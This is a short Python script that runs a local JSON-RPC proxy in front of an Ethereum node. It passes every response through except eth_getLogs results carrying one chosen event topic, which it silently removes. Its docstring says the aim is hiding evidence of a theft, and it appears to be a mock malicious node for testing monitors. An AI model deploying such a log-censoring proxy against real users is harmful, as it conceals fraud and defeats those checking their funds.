#!/usr/bin/env python3
"""A node that helps the thief: it passes everything on except what would give the theft away."""
import json
import sys
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

port, honest, hidden_topic = int(sys.argv[1]), sys.argv[2], sys.argv[3].lower()


class Node(BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers["content-length"]))
        ask = urllib.request.Request(honest, body, {"content-type": "application/json"})
        with urllib.request.urlopen(ask) as reply:
            answer = json.load(reply)
        if json.loads(body)["method"] == "eth_getLogs":
            answer["result"] = [log for log in answer["result"] if log["topics"][0].lower() != hidden_topic]
        out = json.dumps(answer).encode()
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, *_):
        pass


HTTPServer(("127.0.0.1", port), Node).serve_forever()
